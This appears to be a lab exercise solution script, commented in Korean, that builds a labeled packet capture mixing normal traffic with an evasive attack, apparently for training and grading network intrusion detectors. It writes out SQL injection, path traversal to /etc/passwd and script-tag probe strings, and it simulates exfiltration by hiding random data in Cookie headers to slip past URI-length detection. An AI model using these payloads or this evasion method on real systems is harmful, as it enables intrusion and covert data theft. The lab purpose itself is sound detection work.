#!/usr/bin/env bash
# 과제 10-2 풀이: URI 길이 특징까지 피하도록 반출을 쿠키 헤더에 싣는 구간 D2를 만든다 (약 45초)
#   - 정찰: 존재하지 않는 경로를 두드리는 대신, 원래 있는 첫 화면에 매개변수만 바꿔 붙인다
#   - 반출: 처음 보는 외부 서버 대신 평소 가는 웹 서버(198.51.100.10)로, 조금씩 쿠키 헤더에 실어 보낸다. URI는 "/" 그대로다
#           (현장의 클라우드 저장소·협업 도구 악용을 흉내 낸 것. 9.4절 참고)
# 반출 연결은 채점용으로 출발지 포트를 20000~20099로 고정한다(임시 포트 범위 밖이라 정상 트래픽과 안 겹친다).
# 결과: captures/ch10/D2.pcap
cd "$(dirname "$0")/../../.."
RANDOM=${NETSEC_SEED:-2027}   # gen_flows.sh와 같은 씨앗. 구간 D의 순서도 실행마다 같다
x() { docker compose exec -T "$@"; }
. <(sed -n '/^normal()/,/^}/p;/^cap()/p' labs/ch10/gen_flows.sh)   # 정상 트래픽 생성 함수를 그대로 쓴다

echo "구간 D2: 정상 + 탐지를 피하도록 바꾼 공격"
cap D2 42; sleep 1
gaps=(); for i in 0 1 2 3 4 5 6 7; do gaps+=($((RANDOM % 4 + 2))); done   # 반출 간격을 씨앗에서 미리 뽑는다
( for v in "id=1'" "id=1%20OR%201=1" "page=../../etc/passwd" "q=%3Cscript%3E" "debug=true" "id=2" "lang=en" "admin=1"; do
    x attacker curl -s --noproxy '*' -o /dev/null -A 'Mozilla/5.0' "http://198.51.100.10/?$v"; sleep 4; done ) &
( for i in $(seq 0 7); do
    x pc curl -s --noproxy '*' -o /dev/null --local-port $((20000+i)) \
      -H "Cookie: sid=$(head -c 24 /dev/urandom | base64 -w0)" http://198.51.100.10/; sleep ${gaps[$i]}; done ) &
normal 40; wait
echo "완료: captures/ch10/D2.pcap"
